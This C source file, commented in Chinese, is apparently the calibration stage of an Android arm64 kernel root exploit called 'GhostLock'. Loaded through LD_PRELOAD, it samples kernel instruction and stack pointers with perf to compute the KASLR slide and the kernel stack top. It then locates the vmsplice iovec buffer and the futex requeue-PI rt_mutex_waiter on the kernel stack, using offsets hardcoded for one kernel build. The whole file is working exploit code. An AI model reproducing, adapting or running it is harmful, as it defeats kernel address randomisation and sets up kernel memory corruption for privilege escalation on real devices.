/* calib.c — 栈几何标定（GhostLock 移植用）
 *
 * 目的：在「本内核」上直接测出两个关键栈地址相对内核栈顶 top 的偏移：
 *   - vmsplice 的 iovec 栈缓冲（iovstack）地址  → import_iovec 的拷贝目标
 *   - futex WAIT_REQUEUE_PI 的 struct rt_mutex_waiter 地址
 * 方法：perf CPU-clock 采样自己的内核 IP+SP；同一个线程里 top 恒定，
 *       IP 落在目标函数体内时，SP 就是该函数的帧底（函数体内不 mov sp）。
 * 静态依据（C.05 vmlinux）：
 *   SyS_vmsplice: sub sp,sp,#0x1f0 ; iovstack = sp + 0x80
 *   do_futex    : mov x29,sp ; sub sp,sp,#0x1c0 ;
 *                 rt_mutex_init_waiter(x29-0xC0) → waiter = sp + 0x100
 * 用法：LD_PRELOAD=calib.so /system/bin/sleep 8；结果看 logcat -s ghostlock
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stdarg.h>
#include <unistd.h>
#include <errno.h>
#include <dlfcn.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/uio.h>
#include <linux/perf_event.h>
#include <linux/futex.h>
#include <time.h>

#define BASE 0xffffff8008080000ULL
#define OFF_ENTRY 0x3fd4ULL          /* el0_svc_naked+8 */
#define OFF_VMSPLICE 0x24e9b8ULL     /* SyS_vmsplice */
#define OFF_DOFUTEX 0x0f57ecULL      /* do_futex */
#define VMSPLICE_SPAN 0x1000
#define DOFUTEX_SPAN 0x1c08

static int (*p_log)(int, const char *, const char *, ...) = 0;
static void L(const char *fmt, ...)
{
	char b[512];
	va_list ap; va_start(ap, fmt);
	vsnprintf(b, sizeof b, fmt, ap);
	va_end(ap);
	if (p_log) p_log(4, "ghostlock", "%s", b);
}

static char *g_data; static size_t g_dsz;
static struct perf_event_mmap_page *g_meta;
static int g_fd = -1;
static uint64_t g_slide, g_top;

static int perf_open(void)
{
	struct perf_event_attr pe; memset(&pe, 0, sizeof pe);
	pe.type = PERF_TYPE_SOFTWARE; pe.size = sizeof(pe);
	pe.config = PERF_COUNT_SW_CPU_CLOCK;
	pe.sample_period = 500;
	pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
	pe.sample_regs_intr = (1ULL << 31);   /* PERF_REG_ARM64_SP */
	pe.exclude_user = 1; pe.wakeup_events = 1;
	g_fd = syscall(SYS_perf_event_open, &pe, 0, -1, -1, 0);
	if (g_fd < 0) { L("[c] perf errno=%d", errno); return -1; }
	size_t pg = 4096; g_dsz = pg * 32;
	char *base = mmap(NULL, pg + g_dsz, PROT_READ|PROT_WRITE, MAP_SHARED, g_fd, 0);
	if (base == MAP_FAILED) { L("[c] mmap errno=%d", errno); return -1; }
	g_meta = (void *)base; g_data = base + pg;
	return 0;
}

static void rd(unsigned long tail, void *dst, size_t n)
{
	unsigned long off = tail % g_dsz;
	if (off + n <= g_dsz) memcpy(dst, g_data + off, n);
	else { size_t k = g_dsz - off; memcpy(dst, g_data + off, k); memcpy((char *)dst + k, g_data, n - k); }
}

/* 回调式消费样本：返回已处理的 head */
static unsigned long drain(void (*cb)(uint64_t ip, uint64_t sp, void *u), void *u)
{
	unsigned long head = g_meta->data_head, tail = g_meta->data_tail;
	char tmp[256];
	while (tail < head) {
		struct perf_event_header h;
		rd(tail, &h, sizeof h);
		if (h.size < sizeof h || h.size > sizeof tmp) break;
		if (h.type == PERF_RECORD_SAMPLE) {
			rd(tail, tmp, h.size);
			cb(*(uint64_t *)(tmp + 8), *(uint64_t *)(tmp + 24), u);
		}
		tail += h.size;
	}
	g_meta->data_tail = head;
	return head;
}

/* ---------- 阶段 0：slide + top ---------- */
static uint64_t ipcnt[64], ipval[64]; static int nip;
static void cb_hot(uint64_t ip, uint64_t sp, void *u)
{
	(void)sp; (void)u;
	int k; for (k = 0; k < nip; k++) if (ipval[k] == ip) { ipcnt[k]++; return; }
	if (nip < 64) { ipval[nip] = ip; ipcnt[nip] = 1; nip++; }
}
static int cb_top_hit;
static void cb_top(uint64_t ip, uint64_t sp, void *u)
{
	(void)u;
	if (ip == BASE + g_slide + OFF_ENTRY) { g_top = sp + 0x140; cb_top_hit = 1; }
}

/* ---------- 阶段 1/2：目标函数内 SP 直方图 ---------- */
#define NSP 24
static uint64_t spval[NSP], spcnt[NSP]; static int nsp; static uint64_t lo, hi;
static void cb_span(uint64_t ip, uint64_t sp, void *u)
{
	(void)u;
	if (ip < lo || ip >= hi) return;
	int k; for (k = 0; k < nsp; k++) if (spval[k] == sp) { spcnt[k]++; return; }
	if (nsp < NSP) { spval[nsp] = sp; spcnt[nsp] = 1; nsp++; }
}
static uint64_t best_sp(void)
{
	uint64_t best = 0, bc = 0; int k;
	for (k = 0; k < nsp; k++) if (spcnt[k] > bc) { bc = spcnt[k]; best = spval[k]; }
	return best;
}

static void phase_hot(void)
{
	for (int c = 0; c < 200; c++) {
		for (int i = 0; i < 2000; i++) syscall(SYS_getpid);
		__sync_synchronize();
		drain(cb_hot, NULL);
	}
	/* 最热 IP 里找 slide：ip - BASE - anchor 必须是 2MB 对齐且范围合理 */
	static const uint32_t anchors[] = {0x3fd4,0x3ff4,0x3fe0,0x3fe8,0x3ff8,0x4000,0x3fcc};
	uint64_t bestc = 0; int bk = -1; int k;
	for (k = 0; k < nip; k++) if (ipcnt[k] > bestc) { bestc = ipcnt[k]; bk = k; }
	for (k = 0; k < nip && !g_slide; k++) {
		if (k != bk && ipcnt[k] * 4 < bestc) continue;
		for (unsigned a = 0; a < sizeof anchors / sizeof *anchors; a++) {
			uint64_t sl = ipval[k] - BASE - anchors[a];
			if ((sl & 0x1fffffULL) == 0 && sl > 0x100000 && sl < 0x4000000000ULL) { g_slide = sl; break; }
		}
	}
	L("[c] slide=%016lx hot=%016lx (n=%d)", g_slide, bk >= 0 ? ipval[bk] : 0, nip);
}

static void phase_top(void)
{
	for (int c = 0; c < 40 && !g_top; c++) {
		for (int i = 0; i < 3000; i++) syscall(SYS_getpid);
		__sync_synchronize();
		drain(cb_top, NULL);
	}
	L("[c] top=%016lx hit=%d", g_top, cb_top_hit);
}

static void phase_vmsplice(void)
{
	struct iovec iov[8]; char buf[64];
	for (int i = 0; i < 8; i++) { iov[i].iov_base = buf; iov[i].iov_len = 8; }
	nsp = 0; lo = BASE + g_slide + OFF_VMSPLICE; hi = lo + VMSPLICE_SPAN;
	for (int c = 0; c < 400; c++) {
		for (int i = 0; i < 1000; i++) syscall(SYS_vmsplice, -1, iov, 8, 0);
		__sync_synchronize();
		drain(cb_span, NULL);
	}
	uint64_t sp = best_sp();
	L("[c] vmsplice sp=%016lx n=%d iovstack=%016lx off_from_top=%s",
	  sp, nsp, sp ? sp + 0x80 : 0, g_top && sp ? "calc" : "n/a");
	if (sp) L("[c]   A=top-0x%llx", (unsigned long long)(g_top - (sp + 0x80)));
}

static void phase_futex(void)
{
	static int a, b; struct timespec ts = {0, 1000000};
	nsp = 0; lo = BASE + g_slide + OFF_DOFUTEX; hi = lo + DOFUTEX_SPAN;
	for (int c = 0; c < 400; c++) {
		for (int i = 0; i < 1000; i++)
			syscall(SYS_futex, &a, 11 /*WAIT_REQUEUE_PI*/, 0x12345, &ts, &b, 0);
		__sync_synchronize();
		drain(cb_span, NULL);
	}
	uint64_t sp = best_sp();
	L("[c] do_futex sp=%016lx n=%d waiter=%016lx", sp, nsp, sp ? sp + 0x100 : 0);
	if (sp) L("[c]   W=top-0x%llx", (unsigned long long)(g_top - (sp + 0x100)));
}

__attribute__((constructor))
static void calib_main(void)
{
	void *h = dlopen("liblog.so", RTLD_NOW);
	if (h) p_log = (int (*)(int, const char *, const char *, ...))dlsym(h, "__android_log_print");
	L("[c] calib start pid=%d", getpid());
	if (perf_open() < 0) return;
	phase_hot();
	if (!g_slide) { L("[c] no slide, abort"); return; }
	phase_top();
	phase_vmsplice();
	phase_futex();
	L("[c] calib done top=%016lx", g_top);
}
